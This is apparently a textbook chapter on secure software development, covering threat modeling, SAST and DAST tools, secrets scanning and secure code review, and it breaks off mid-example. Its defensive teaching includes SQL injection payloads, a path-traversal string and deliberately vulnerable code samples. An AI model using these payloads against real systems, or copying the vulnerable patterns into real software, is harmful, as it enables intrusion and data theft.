# Chapter 17: Secure Software Development Lifecycle (SSDLC) & Application Security

Software is eating the world, and insecure software is eating our security. The average cost of a data breach in 2024 is **$4.88 million** (IBM Cost of a Data Breach Report). Most of those breaches exploit vulnerabilities that proper secure development practices would have caught months before any attacker got there. This chapter covers the entire spectrum — from threat modeling in the design phase to runtime DAST scanning — with the goal of making security an intrinsic property of your software rather than a feature bolted on at the end.

---

## 1. SSDLC Overview

### Traditional SDLC vs Secure SDLC

Think of building a house. The traditional SDLC is like hiring an architect, building the house, moving in — and then hiring a safety inspector who tells you the load-bearing walls are in the wrong place. Fixing it costs 10x what it would have cost to place them correctly in the first place.

The traditional SDLC phases:
1. **Requirements** - what does the software need to do?
2. **Design** - how will it be built architecturally?
3. **Development** - write the code
4. **Testing** - does it work? (functional testing)
5. **Deployment** - ship it to production
6. **Maintenance** - keep it running

Security is often completely absent from steps 1-4, then bolted on at step 5 via a "security scan" before deployment. The result: security team finds 47 critical vulnerabilities the week before launch. Teams either delay the launch (business impact) or ship insecure code (security impact). Neither is good.

**The IBM/NIST finding on cost of fixing bugs:**
- **$100** in requirements phase - just updating a document
- **$1,500** in design phase - redesigning a component
- **$10,000** in development - rewriting code
- **$25,000** in testing - fix + regression testing + validation
- **$100,000+** in production - incident response + remediation + reputation damage

This is why "shift left" is not just a buzzword. Moving security earlier in the pipeline is directly, measurably cost-effective.

### Security Activities at Each SDLC Phase

```
SSDLC Phases with Security Activities:
========================================

[Requirements]-->[Design]-->[Development]-->[Testing]-->[Deploy]-->[Operate]
     |               |            |               |           |          |
  Security        Threat        SAST            DAST       Config    Monitor
  Reqs            Modeling      SCA             PenTest    Review    Alerts
  Abuse           Architecture  Code            Fuzzing    IaC Scan  Patch
  Cases           Review        Review          Security   Hardening Vuln Disc
  Compliance      Threat        Secrets         Regression WAF/CDN   SIEM
  Reqs            Dragon        Detection       Tests      Signing   SOC

Cost:       $100        $1,500      $10,000       $25,000    $100K+   $1M+

Shift-Left means catching issues at $100, not at $1M.
```

**Requirements Phase - Security Requirements:**
- Identify compliance requirements: PCI-DSS (payment data), HIPAA (healthcare), GDPR (EU personal data), SOC 2 (SaaS)
- Write explicit security requirements: "All passwords must be hashed with Argon2id with minimum work factor of 3"
- Define abuse cases: what will malicious users try to do? (opposite of use cases)
- Example abuse case: "An unauthenticated attacker will attempt to access another user's account by manipulating URL parameters"
- If you don't define security requirements, you can't test against them later

**Design Phase - Architecture Review and Threat Modeling:**
- Threat modeling (covered in depth in Section 2)
- Architecture review: does the design introduce unnecessary security risks?
- Security design patterns: defense in depth, least privilege, separation of duties
- Trust boundaries: where does untrusted data enter the system?
- Data classification: which data is sensitive and how must it be protected?

**Development Phase - Secure Coding:**
- Secure coding standards: organization-specific guidelines (based on CERT, OWASP)
- SAST scanning in IDE (developer sees issues in real-time)
- Code review with security checklist
- Secrets management: never hardcode credentials
- Pre-commit hooks: catch issues before they enter git history

**Testing Phase - Security Testing:**
- Dynamic Application Security Testing (DAST)
- Penetration testing (manual + automated)
- Fuzz testing: random/malformed input to crash applications and find edge cases
- Security regression tests: ensure previously fixed vulnerabilities don't return
- API security testing: test every endpoint for authz, input validation

**Deployment Phase - Hardened Configuration:**
- Configuration hardening (CIS benchmarks)
- IaC security scanning (Checkov, tfsec)
- Container image scanning before promotion to production
- Infrastructure review: firewall rules, network ACLs, security groups
- WAF configuration

**Operations Phase - Continuous Security:**
- Runtime monitoring and anomaly detection
- Patch management: apply security patches within SLA timeframes
- Vulnerability disclosure program: how do external researchers report issues?
- Incident response: defined runbooks for when something goes wrong
- Annual or continuous penetration testing

### Microsoft SDL (Security Development Lifecycle)

In the early 2000s, Microsoft was the most attacked software company in the world. Windows XP was riddled with security vulnerabilities. Worms like Code Red, Nimda, and Slammer exploited Windows vulnerabilities at scale, causing billions in damage worldwide.

In January 2002, Bill Gates sent his famous "Trustworthy Computing" memo to all Microsoft employees. Microsoft halted Windows development for **two months** to train every engineer on security. This became the Security Development Lifecycle (SDL).

Microsoft SDL key requirements:
- Mandatory security training for all engineers (annually updated)
- Security requirements defined at project kickoff
- Threat modeling for every feature that processes untrusted data
- Secure design review before implementation begins
- Static analysis tools with banned functions list (removes vulnerable C/C++ functions like gets(), strcpy())
- Fuzz testing (Microsoft pioneered automated fuzzing)
- Final security review gate before shipping
- Incident response plan: how will you respond post-release?

Result: measurable reduction in post-ship vulnerabilities. Microsoft SDL is now published as guidance for other organizations and influenced every major SDLC security framework.

### OWASP SAMM (Software Assurance Maturity Model)

SAMM helps organizations assess and improve their software security program. It's like a GPS that shows where you are and provides a route to where you need to go.

**5 business functions:**
1. **Governance** - policies, compliance management, education and guidance for developers
2. **Design** - threat assessment, security requirements definition, security architecture
3. **Implementation** - secure build processes, secure deployment, defect management
4. **Verification** - architecture assessment, requirements-driven testing, security testing
5. **Operations** - incident management, environment management, operational management

Each practice has 3 maturity levels:
- **Level 1**: Basic understanding, ad-hoc activities, reactive approach
- **Level 2**: Defined processes, some automation, proactive approach
- **Level 3**: Optimized, measured, continuously improved, organization-wide

Use SAMM to benchmark where your organization is today, and create a multi-year security improvement roadmap with measurable milestones.

### BSIMM (Building Security In Maturity Model)

BSIMM takes a different approach from SAMM: it's **descriptive** (what 130+ real companies actually DO) rather than prescriptive (what they SHOULD do). It's based on years of observing software security programs across financial services, technology, healthcare, and other sectors.

121 security activities are organized across 12 practices in 4 domains. You can benchmark against companies in your specific industry vertical: "We're doing 45 of the 121 activities. Financial services companies of our size average 67. Here's our gap and here's what it would take to close it."

BSIMM is especially persuasive for executive conversations: "Our competitors are investing more in software security. Here's the data. Here's what we need to do to remain competitive and reduce risk."

---

## 2. Threat Modeling

Threat modeling is the practice of **thinking like an attacker before you build**, so you design defenses while the cost is cheap. It's the security equivalent of a safety engineer reviewing architectural blueprints before construction begins, rather than after the building is occupied.

Without threat modeling, security vulnerabilities are discovered by attackers in production. With threat modeling, they're found by your own team in the design phase when fixing them costs almost nothing.

**The four core questions (Adam Shostack's framework):**
1. **What are we building?** (system diagram, data flows, components, users)
2. **What can go wrong?** (threats using STRIDE/PASTA/attack trees)
3. **What are we going to do about it?** (mitigations, design changes, acceptance)
4. **Did we do a good job?** (review, validation, test cases from threats)

### STRIDE Model - Deep Dive

STRIDE was invented at Microsoft in 1999 by Loren Kohnfelder and Praerit Garg. It's an acronym covering six categories of security threats. Apply it systematically to every component in your system.

Let's apply STRIDE to a **concrete, realistic example: a web application login system** with:
- Login form (username + password)
- Session management (JWT or server-side sessions)
- Database (user credentials)
- Audit logging

**S - Spoofing (Authentication Threats)**

Spoofing means an attacker claims to be someone they're not.

Threats against our login system:
- **Credential stuffing**: Attacker takes breached passwords from RockYou/COMB database and tries them on our login form. If users reuse passwords from other sites, attacker gets in as them.
- **Session fixation**: Attacker sets a known session ID in the victim's browser before they log in. Victim logs in, that session ID becomes authenticated. Attacker uses the same session ID to gain authenticated access.
- **Session hijacking**: Attacker steals session cookie via XSS or network sniffing (if HTTP not HTTPS). Uses stolen cookie to impersonate victim.
- **Phishing**: Attacker creates lookalike login page, tricks victim into entering credentials, captures them.

Mitigations:
- Multi-Factor Authentication (prevents credential stuffing even if password known)
- Regenerate session ID after successful login (prevents session fixation)
- HTTPS everywhere + Secure cookie flag (prevents network sniffing)
- FIDO2/WebAuthn (prevents phishing - credential is domain-bound)
- Breached password detection (check against HaveIBeenPwned at registration/login)

**T - Tampering (Integrity Threats)**

Tampering means an attacker modifies data they shouldn't be able to modify.

Threats:
- **SQL injection in login form**: `' OR '1'='1` in password field modifies the authentication query to always return true, bypassing authentication entirely. Classic attack.
- **MITM on HTTP traffic**: If login form served over HTTP, attacker on same network intercepts credentials or injects malicious JavaScript into the login page.
- **Cookie tampering**: If session stores user role in an unsigned cookie `role=user`, attacker changes it to `role=admin`. Works if not signed/encrypted.
- **Password hash tampering**: If attacker gets database access, change password hash to known hash, then login with that password.

Mitigations:
- Parameterized queries (prevents SQLi at driver level)
- HTTPS/TLS for all traffic (prevents MITM)
- Signed + encrypted cookies OR server-side sessions (prevents cookie tampering)
- Database access controls + encryption at rest (reduces impact of DB access)

**R - Repudiation (Non-Repudiation Threats)**

Repudiation means a user can deny performing an action because there's no proof.

Threats:
- User changes their password, then claims their account was hacked. If no audit log exists, no way to prove it.
- Attacker logs in as admin, deletes records, denies it was them. If logs are mutable or absent, no forensic trail.
- Insider threat: employee accesses sensitive data, claims they didn't. Without user-action logging, no proof.

Mitigations:
- Immutable audit logs for all authentication events (login success, failure, logout, password change, MFA enrollment)
- Log: timestamp, user ID, action, source IP, user-agent, session ID
- Append-only log storage (CloudWatch, Splunk, Elasticsearch with WORM settings)
- Digital signatures on critical audit log entries (tamper-evident)
- Store logs separately from application data (compromise of app server doesn't compromise logs)

**I - Information Disclosure (Confidentiality Threats)**

Information disclosure means sensitive data is exposed to unauthorized parties.

Threats:
- **Username enumeration**: Different error messages for "username doesn't exist" vs "wrong password" lets attackers build lists of valid usernames. Then use those for targeted attacks.
- **Stack trace in error response**: `SELECT * FROM users WHERE id = '' -- Error: Table 'users' doesn't exist in database 'prod_db'` reveals database name, table structure, technology stack.
- **Passwords in logs**: `INFO: Login attempt for user=alice, password=S3cr3t!23` - logs a password that might be stored for years.
- **Plaintext password storage**: If database breached and passwords are MD5-hashed or plaintext, all user passwords exposed immediately.
- **Password in URL**: GET `/reset?token=abc&password=NewPass123` - URL logged by web servers, browser history, Referer headers. Password exposed.

Mitigations:
- Generic error messages: "Invalid username or password" for BOTH wrong username and wrong password (same message, same timing via constant-time comparison)
- Never expose stack traces to clients - log server-side, return error ID to user
- Never log passwords, tokens, or sensitive PII
- Argon2id/bcrypt for password hashing (adaptive, slow, salted)
- POST for credential submission, never GET
- Scrub sensitive fields from logs using a log sanitizer library

**D - Denial of Service (Availability Threats)**

DoS means the legitimate service becomes unavailable to real users.

Threats:
- **Login endpoint flooding**: No rate limiting means attacker sends 10,000 login requests/second, exhausting server CPU, memory, or DB connections. Legitimate users can't log in.
- **Account lockout as DoS**: If lockout triggers at 5 failures and attacker knows valid usernames, they can lock out ALL accounts by sending 5 wrong-password attempts per account.
- **bcrypt CPU exhaustion**: bcrypt is intentionally slow. At work factor 12, each verification takes ~250ms. 1,000 concurrent requests = 250 seconds of CPU. An attacker can DoS the server with authentication requests alone.
- **Password reset token flooding**: Generate millions of reset tokens to fill the database or flood the victim's email inbox.

Mitigations:
- Rate limiting per IP (X-RateLimit-Limit headers, 5 attempts per minute)
- Global rate limiting (protect server even from distributed sources)
- CAPTCHA after N failures (breaks automated attacks without locking accounts)
- Progressive delays: 1st failure instant, 5th failure 5-second delay, 10th failure CAPTCHA
- bcrypt work factor balanced: 12 is good, 15 might enable DoS
- DDoS protection at network edge (Cloudflare, AWS Shield)

**E - Elevation of Privilege (Authorization Threats)**

EoP means a user gains access beyond what they're permitted to have.

Threats:
- **IDOR after login**: Dashboard is at `/account?id=1234`. Authenticated user changes to `/account?id=1235` and accesses another user's data. Authentication passed but authorization failed.
- **Missing admin check**: `/admin/users` endpoint checks authentication (is user logged in?) but not authorization (does user have admin role?). Any logged-in user can access admin functions.
- **SQL injection bypassing auth**: `' OR '1'='1'--` in password field may bypass the WHERE clause entirely: `SELECT * FROM users WHERE username='' OR '1'='1'--' AND password='...'` - returns first user (often admin).
- **JWT role tampering**: If JWT stores `{"role": "user"}` and the signature isn't verified, change to `{"role": "admin"}` and forge the token.

Mitigations:
- Authorization check on EVERY request, not just on pages (defense in depth)
- Object-level authorization: verify the requesting user OWNS the resource (IDOR prevention)
- Deny by default: if no explicit allow rule, deny access
- Parameterized queries (prevents SQLi auth bypass)
- JWT signature verification with algorithm pinning (prevents role tampering)

```
Data Flow Diagram with Trust Boundaries and STRIDE Threats:
============================================================

[User Browser]~~INTERNET~~[Web Server]---[App Server]---[Database]
      |                         |               |               |
      |     Trust Boundary #1   |  Boundary #2  |  Boundary #3  |
      |   ====================  |  ===========  |  ===========  |
      |                         |               |               |
  S: Session hijack        S: Auth bypass   S: Service     S: Priv esc
  T: Form tampering        T: Path traversal T: API abuse   T: SQL inject
  R: Deny action           I: Error leakage  R: No audit    R: No audit
  I: Credential theft      D: DDoS flood     D: Resource    I: Data exfil
  D: Browser DoS           E: IDOR           E: Priv esc    E: Schema dump
  E: XSS → priv esc

Trust Boundary Rules:
=====================
External/Internet    DMZ/Edge          Internal         Data Layer
    Untrusted       Semi-trusted        Trusted         Highly trusted
    Validate ALL    Validate most      Validate from    Encrypt + audit
    input           input              lower zones      ALL access
```

### PASTA (Process for Attack Simulation and Threat Analysis)

PASTA is a 7-stage, risk-centric threat modeling methodology that frames security in business terms rather than purely technical ones. Created by Tony UcedaVelez and Marco Morana.

**Stage 1: Define Business Objectives**
What are the critical business processes that must be protected? What is the business impact if they're compromised? Example: "Our payment processing generates $5M/day. A breach of payment data triggers PCI-DSS Level 1 compliance requirements and potential $10M fines. Authentication failure could allow fraudulent transactions."

**Stage 2: Define Technical Scope**
Enumerate all systems in scope: web app, mobile app, REST APIs, databases, cloud infrastructure, CDN, third-party integrations. Map dependencies and external connections.

**Stage 3: Application Decomposition**
Create Data Flow Diagrams (DFDs) showing all components, data flows, data stores, external entities, and trust boundaries. Enumerate ALL entry points (API endpoints, file uploads, WebSockets, webhooks) and ALL exit points.

**Stage 4: Threat Analysis**
Use threat intelligence to identify threats relevant to your system and industry. OWASP Top 10 for web apps, MITRE ATT&CK for advanced persistent threats, CVEs for your specific technology stack. What threat actors target your sector?

**Stage 5: Vulnerability Analysis**
Map known vulnerabilities to your specific system. SAST results, DAST findings, SCA reports, previous pen test results, CVEs in your dependencies.

**Stage 6: Attack Modeling**
Build attack trees. Enumerate attack paths from threat actor entry to business impact. Score each: likelihood (based on threat intel + vulnerability presence) x impact (business cost).

**Stage 7: Risk Analysis and Remediation**
Prioritize by risk score. Create remediation roadmap. For each finding: cost of mitigation vs expected loss if not mitigated. Update threat model as system evolves (treat it as a living document).

**STRIDE vs PASTA:** STRIDE is faster and more tactical (good for individual features in a sprint). PASTA is more comprehensive and business-aligned (good for new product lines or annual security reviews). Many organizations use STRIDE for day-to-day and PASTA for major initiatives.

### Attack Trees

Attack trees model how an attacker achieves a goal using hierarchical AND/OR logic. The root is the attacker's objective. Children are methods to achieve the parent. AND nodes require ALL children to succeed. OR nodes need only ONE child to succeed.

```
ATTACK TREE: "Steal User Database from Web Application"
=========================================================

[ROOT] Steal User Database (Goal)
              |
         [OR] (Any of these paths works)
              |
    +---------+---------+
    |                   |
[SQL Injection]    [Application RCE]
    |                   |
  [OR]               [OR]
    |                   |
 [Login]  [Search]  [File Upload]  [Dependency CVE]
  Form     Field      RCE              Exploit
    |         |          |                 |
  [AND]     [AND]      [AND]            [AND]
    |         |          |                 |
[Find     [Find      [Find          [Find vuln
 vuln]     vuln]      upload]        component]
    |         |          |                 |
[Craft    [Craft      [Upload        [Exploit
 payload]  payload]    webshell]      CVE]
    |         |          |                 |
[Exfil    [Exfil      [Execute       [Execute
 via SQL]  via SQL]    RCE]           RCE]

Assign to leaf nodes:
- SQLi in Login Form: Likelihood=0.4, Attacker-Effort=Low
- File Upload RCE: Likelihood=0.2, Attacker-Effort=Medium
- Dependency CVE (if Log4Shell present): Likelihood=0.9, Attacker-Effort=Very Low

Prioritize mitigations against high-likelihood, low-effort paths first.
```

### Threat Modeling Tools

**OWASP Threat Dragon (Recommended for most teams):**
- Free, open-source, browser-based (no installation needed)
- Draw DFDs with trust boundaries, data flows, processes
- Generates STRIDE threats automatically per component
- JSON format: version-controllable, diff in PRs
- GitHub/GitLab integration: store threat models alongside code
```bash
# Run locally with Docker:
docker run -p 3000:3000 -v $(pwd):/app/public/threatmodels owasp/threat-dragon:latest
# Or use the hosted version at: https://www.threatdragon.com/
```

**Microsoft Threat Modeling Tool:**
- Free Windows desktop application
- Very good for teams new to threat modeling
- Auto-generates comprehensive STRIDE analysis from DFD
- Limitation: Windows-only, somewhat dated UI

**IriusRisk (Enterprise):**
- Cloud SaaS, significant licensing cost
- Integrates with JIRA: threat findings become backlog tickets automatically
- Pre-built threat pattern libraries for AWS, Azure, GCP, OWASP Top 10
- Good for: organizations with 20+ development teams
- Can import architecture from draw.io or Visio

---

## 3. Secure Code Review

### Static Application Security Testing (SAST)

SAST is like a spell-checker for security vulnerabilities. It reads source code without executing it, looking for patterns that indicate security flaws. The key technical concept is **taint analysis**: tracking data from a "source" (user-controlled input) through the code to a "sink" (dangerous function).

**How SAST works technically:**

1. **Lexical Analysis**: tokenize source code into language tokens
2. **Parse to AST**: build Abstract Syntax Tree representing code structure
3. **Control Flow Graph (CFG)**: map all possible execution paths
4. **Taint Analysis**: mark user-controlled data as "tainted", follow it through variable assignments and function calls
5. **Sink Detection**: when tainted data reaches a dangerous function (SQL query, exec, innerHTML, etc.) → alert
6. **Pattern Rules**: apply pre-written security rules to AST nodes

```
SAST Taint Analysis Example (Python):
=======================================

def search_users(request):
    name = request.GET['name']        # SOURCE: user input [TAINTED]
    name_upper = name.upper()         # TAINTED propagates through transformation
    
    query = "SELECT * FROM users "    
           + "WHERE name='" + name_upper + "'"  # TAINTED reaches SQL [SINK!]
    
    db.execute(query)                 # ALERT: SQL INJECTION
    
Taint Flow: request.GET -> name -> name_upper -> query -> db.execute()
                [source]  [tainted]  [tainted]   [tainted]  [sink=danger]

Fix: Use parameterized query
    db.execute("SELECT * FROM users WHERE name = %s", (name_upper,))
    Now user data NEVER becomes part of SQL syntax
```

### Semgrep - Deep Dive

Semgrep uses pattern matching on Abstract Syntax Trees rather than regex. This means it understands code structure — it won't match text inside comments or strings, and it understands that `f"SELECT {param}"` and `"SELECT " + param` are semantically equivalent.

```yaml
# Semgrep rule: detect SQL injection via string concatenation
rules:
  - id: sql-injection-string-concat
    languages: [python, java, javascript, go]
    message: |
      Possible SQL injection: user input concatenated into SQL query.
      Use parameterized queries: db.execute("SELECT ... WHERE id = %s", (user_id,))
    severity: ERROR
    patterns:
      - pattern-either:
          # Pattern 1: direct concatenation in execute
          - pattern: $DB.execute("..." + $USER_INPUT)
          # Pattern 2: f-string interpolation
          - pattern: $DB.execute(f"...{$USER_INPUT}...")
          # Pattern 3: concatenation then execute (multiline!)
          - pattern: |
              $QUERY = "..." + $USER_INPUT
              ...
              $DB.execute($QUERY)
    metadata:
      cwe: "CWE-89"
      owasp: "A03:2021 - Injection"
      references:
        - https://owasp.org/Top10/A03_2021-Injection/
```

```bash
# Run Semgrep:
semgrep --config=p/owasp-top-ten ./src        # Community OWASP ruleset
semgrep --config=p/python ./src                # Python-specific rules
semgrep --config=sql-injection-rule.yaml ./src # Custom rule

# CI mode (exits with code 1 on findings):
semgrep --config=p/owasp-top-ten --error ./src

# JSON output for pipeline integration:
semgrep --config=p/owasp-top-ten --json ./src > semgrep-results.json
```

### SonarQube

SonarQube is the enterprise standard for code quality + security combined. It scans 30+ languages and provides both security findings and code quality metrics (complexity, duplication, test coverage), making it easier to sell to management as a "code health" platform.

Key concepts:
- **Quality Gates**: configurable thresholds — block a PR/merge if it doesn't meet security standards
- **Security Hotspots**: code that MIGHT be vulnerable — needs human review, not confirmed
- **Vulnerabilities**: confirmed security issues from automated analysis
- **Technical Debt Ratio**: aggregate effort to fix all issues as percentage of development time

```bash
# Integrate SonarQube into Maven build:
mvn sonar:sonar \
  -Dsonar.projectKey=my-web-app \
  -Dsonar.host.url=https://sonar.mycompany.com \
  -Dsonar.login=$SONAR_TOKEN \
  -Dsonar.qualitygate.wait=true  # Fail build if quality gate fails
```

**Quality Gate Configuration Example:**
```
Conditions that FAIL the quality gate:
- New Vulnerabilities: > 0 (any new security issue fails)
- New Security Hotspots Reviewed: < 100% (all must be reviewed)
- Coverage on New Code: < 80%
- Duplicated Lines: > 3%
```

### CodeQL (GitHub's Semantic Analysis)

CodeQL is the most powerful SAST tool for complex multi-step vulnerability detection. It compiles your code into a database, then queries that database using QL (a SQL-like query language).

```ql
// CodeQL query: find SQL injection in Java
import java
import semmle.code.java.dataflow.TaintTracking
import semmle.code.java.security.QueryInjection

class SqlInjectionConfig extends TaintTracking::Configuration {
  SqlInjectionConfig() { this = "SqlInjectionConfig" }

  // Source: data from HTTP requests
  override predicate isSource(DataFlow::Node source) {
    source instanceof RemoteFlowSource
  }

  // Sink: SQL execute methods
  override predicate isSink(DataFlow::Node sink) {
    sink instanceof QueryInjectionSink
  }
}

from SqlInjectionConfig config, DataFlow::PathNode source, DataFlow::PathNode sink
where config.hasFlowPath(source, sink)
select sink.getNode(), source, sink, 
       "SQL injection: data flows from $@ to this SQL query", 
       source.getNode(), "user-controlled input"
```

GitHub offers CodeQL scanning free for all public repositories and as part of GitHub Advanced Security for enterprises. It's also available as a CLI tool (cross-platform).

### Bandit (Python Security Scanner)

```bash
# Install and run:
pip install bandit
bandit -r ./src -f json -o bandit-report.json -l -i
# -l: medium+high severity only
# -i: medium+high confidence only

# Key checks Bandit performs:
# B105/B106/B107: hardcoded password in various contexts
# B303: use of MD5 for security purposes
# B304/B305: weak cipher (DES, RC4) or ECB mode
# B307: use of eval()
# B311: use of random module for security
# B501: SSL verification disabled (verify=False)
# B602/B603: subprocess with shell=True or user input
# B608: SQL injection via string concatenation
```

### The False Positive Problem

The dirty secret of SAST: false positive rates of 20-80% are common depending on the tool and codebase. This is not just inconvenient — it's actively harmful. When developers see that 80% of alerts aren't real vulnerabilities, they stop trusting the tool and eventually ignore ALL alerts, including the real ones. This is called **alert fatigue**, and it turns a security tool into security theater.

**Why false positives occur:**
- SAST can't understand runtime context (it doesn't know if data is validated elsewhere)
- Partial analysis: can't see all code paths (dynamic dispatch, reflection, plugins)
- Conservative rules: "this MIGHT be dangerous" rather than "this IS dangerous"
- Framework-unaware: doesn't recognize that your ORM handles parameterization

**Solutions to false positive fatigue:**
1. **Tune before deploying**: Get FP rate below 20% before making it a gate
2. **Start with high-confidence rules only**: severity=ERROR rules are more precise than WARNING
3. **Framework configuration**: tell the tool what frameworks you use
4. **New code only**: don't fail PRs on legacy issues — track them separately
5. **Security champion triage**: designated reviewer per team filters false positives before they block developers
6. **Auditable suppression**: `# nosemgrep: rule-name  # Reason: input validated at line 45 JIRA-1234`
7. **Measure and improve**: track FP rate monthly, commit to reducing it

### Secrets Detection in Code

GitHub found **10 million secrets** exposed in public repositories in 2023 alone. Secrets committed to git are one of the most common breach vectors — and the most avoidable.

**Types of secrets accidentally committed:**
- AWS Access Keys (format: `AKIA[0-9A-Z]{16}`) - give attackers complete AWS environment access
- API keys for paid services (Stripe, Twilio, SendGrid) - financial fraud, data access
- Database passwords - direct database access
- Private keys (`-----BEGIN RSA PRIVATE KEY-----`) - impersonation, data decryption
- OAuth client secrets - account takeover flows
- JWT signing secrets - forge authentication tokens for any user
- GitHub Personal Access Tokens - access to all your repositories
- Docker Hub / registry credentials - push malicious images

```bash
# TruffleHog: deep git history scan with verification
# It ACTUALLY TESTS if the secret is still valid!
trufflehog git https://github.com/org/repo --only-verified
trufflehog git file://. --since-commit HEAD~100 --only-verified

# Gitleaks: fast, configurable, written in Go
gitleaks detect --source=. --report-format=json --report-path=leaks.json
# In CI (scan only new commits):
gitleaks detect --source=. --log-opts="origin/main..HEAD"

# detect-secrets: Yelp's tool, great for pre-commit
pip install detect-secrets
detect-secrets scan > .secrets.baseline
detect-secrets audit .secrets.baseline  # Review each finding
```

**Pre-commit hooks (prevent before commit):**
```yaml
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.18.0
    hooks:
      - id: gitleaks

  - repo: https://github.com/Yelp/detect-secrets
    rev: v1.4.0
    hooks:
      - id: detect-secrets
        args: ['--baseline', '.secrets.baseline']
```

```bash
pip install pre-commit
pre-commit install
# Now every git commit runs these checks first
# Secrets found = commit blocked with explanation
```

**If you accidentally commit a secret (incident response):**
1. **Immediately revoke/rotate the secret** - assume it's already being used by attackers
2. **Check for exploitation**: review CloudTrail/audit logs for the affected service from the time of commit
3. **Remove from git history**:
   ```bash
   # BFG Repo Cleaner (faster than git filter-branch):
   java -jar bfg.jar --replace-text secrets.txt my-repo.git
   git reflog expire --expire=now --all
   git gc --prune=now --aggressive
   git push --force --all
   ```
4. **Notify team**: everyone must delete local clone and reclone
5. **Report if required**: GDPR breach notification within 72 hours if personal data accessed

### Manual Code Review Security Checklist

SAST automates pattern detection but cannot detect business logic flaws, complex authorization bugs, or subtle implementation issues that require understanding context. Manual code review fills these gaps.

**Authentication - check on every endpoint:**
```python
# VULNERABLE: admin endpoint missing authentication entirely
@app.route('/api/admin/users', methods=['GET'])
def list_all_users():
    return User.query.all()
# Attack: curl https://api.example.com/api/admin/users -> gets all users

# SECURE: explicit authentication + authorization
@app.route('/api/admin/users', methods=['GET'])
@require_authentication          # Must have valid session/JWT
@require_role('admin')           # Must have admin role
@audit_log(action='list_users')  # Records who accessed this
def list_all_users():
    users = User.query.all()
    return jsonify([u.to_safe_dict() for u in users])
```

**IDOR - authorization must check ownership:**
```python
# VULNERABLE: authenticated but no ownership check
@require_auth
def get_order(order_id):
    order = Order.query.get(order_id)
    return order  # Any authenticated user can see ANY order!

# Attack: change order_id in URL to access other users' orders

# SECURE: verify the requesting user owns this resource
@require_auth
def get_order(order_id):
    order = Order.query.get_or_404(order_id)
    
    # KEY: check ownership, not just authentication
    if order.user_id != current_user.id and not current_user.has_role('admin'):
        abort(403)  # Forbidden - authenticated but not authorized
    
    return order.to_dict()
```

**Cryptography red flags - flag these immediately:**
```python
# RED FLAG 1: MD5 for passwords - broken, rainbow tables exist
import hashlib
stored = hashlib.md5(password.encode()).hexdigest()  # NEVER

# RED FLAG 2: SHA-256 for passwords without salt/stretching
stored = hashlib.sha256(password.encode()).hexdigest()  # STILL WRONG (fast)

# RED FLAG 3: ECB mode - doesn't hide patterns
from Crypto.Cipher import AES
cipher = AES.new(key, AES.MODE_ECB)  # Google "ECB penguin" to see why

# RED FLAG 4: Hardcoded key
SECRET_KEY = b'hardcoded-secret'  # Lives in git forever

# RED FLAG 5: Math.random() for security tokens (JavaScript)
const token = Math.random().toString(36)  # Predictable!
// Use: require('crypto').randomBytes(32).toString('hex')

# CORRECT: Argon2id for passwords
from argon2 import PasswordHasher
ph = PasswordHasher(time_cost=3, memory_cost=65536, parallelism=4)
hash = ph.hash(password)
ph.verify(hash, provided_password)  # Raises exception if wrong
```

**Error handling - prevent information leakage:**
```python
# BAD: reveals implementation details
@app.errorhandler(Exception)
def handle_all_errors(e):
    return {
        "error": str(e),              # "no such table: users_v2"
        "traceback": traceback.format_exc()  # Full path + line numbers
    }, 500
# Attacker learns: DB schema, file structure, framework, version

# GOOD: log internally, return opaque error to client
@app.errorhandler(Exception)
def handle_all_errors(e):
    error_id = secrets.token_urlsafe(8)
    app.logger.error(
        f"Unhandled exception [error_id={error_id}]",
        exc_info=True,
        extra={"request_id": g.get('request_id')}
    )
    return {"error": "An internal error occurred", "error_id": error_id}, 500
# User gets only: {"error": "An internal error occurred", "error_id": "abc123"}
# Support team can look up "abc123" in logs to find full details
```

---

## 4. Dynamic Application Security Testing (DAST)

DAST is **black-box testing** of a running application. You attack it from the outside — like a real attacker would — without access to source code. You send malicious inputs via HTTP and analyze responses to detect vulnerabilities.

DAST is complementary to SAST:
- SAST finds code-level bugs early in development (but misses runtime behavior)
- DAST finds runtime behavior bugs against running application (but needs running app, slower)
- Together they cover what neither can do alone

Think of DAST as: "having a security researcher with zero source code access try to break your application, on a schedule."

### OWASP ZAP (Zed Attack Proxy)

ZAP is the most widely used free web application security scanner. Maintained by OWASP, it has both a GUI for manual testing and comprehensive automation APIs for CI/CD.

**ZAP Core Components:**
- **Proxy Mode**: intercepts browser traffic, records all requests/responses
- **Spider**: crawls the application discovering all pages and endpoints
- **AJAX Spider**: handles JavaScript-heavy SPAs using a real browser engine
- **Active Scanner**: attacks each discovered endpoint with security payloads
- **Passive Scanner**: analyzes traffic without sending attacks (production-safe)
- **Fuzzer**: automated fuzzing of parameters with custom payload lists

```bash
# ZAP Docker (cross-platform, no installation):

# 1. Baseline scan (passive only, safe for prod-like envs):
docker run -t owasp/zap2docker-stable zap-baseline.py \
  -t https://staging.myapp.com \
  -r zap-baseline-report.html \
  -x zap-baseline-report.xml

# 2. Full scan (active attack - STAGING/DEV ONLY!):
docker run -t owasp/zap2docker-stable zap-full-scan.py \
  -t https://staging.myapp.com \
  -r zap-full-report.html \
  -x zap-full-report.xml \
  -I  # Don't fail on warnings, only errors

# 3. API scan (with OpenAPI/Swagger spec):
docker run -t owasp/zap2docker-stable zap-api-scan.py \
  -t https://staging.myapp.com/openapi.json \
  -f openapi \
  -r zap-api-report.html

# GitHub Actions integration:
- name: ZAP Full Scan
  uses: zaproxy/action-full-scan@v0.10.0
  with:
    target: 'https://staging.myapp.com'
    cmd_options: '-a'    # Use AJAX spider for SPAs
    fail_action: warn    # warn|fail: whether to fail the job
```

**What ZAP actively tests:**
- SQL injection (tests all parameters with SQLi payloads)
- XSS - reflected, stored, DOM-based
- Path traversal (`../../../etc/passwd` in file parameters)
- SSRF (Server-Side Request Forgery)
- XXE (XML External Entity injection)
- Remote file inclusion
- CORS misconfiguration
- Missing security headers (CSP, HSTS, X-Content-Type-Options, X-Frame-Options)
- Insecure cookies (missing Secure, HttpOnly, SameSite attributes)
- Information disclosure in error responses, headers, comments

**Authenticated scanning setup (critical for comprehensive coverage):**
Most application vulnerabilities are only accessible to authenticated users. Without authentication configuration, ZAP misses them.

```python
# ZAP authentication script (Python format for Form-Based Auth):
# Configure in ZAP: Tools > Options > Authentication
# Or use the API:
import requests

# ZAP API to configure form-based auth:
ZAP_API = 'http://localhost:8080'
API_KEY = 'your-zap-api-key'

# Set up authentication
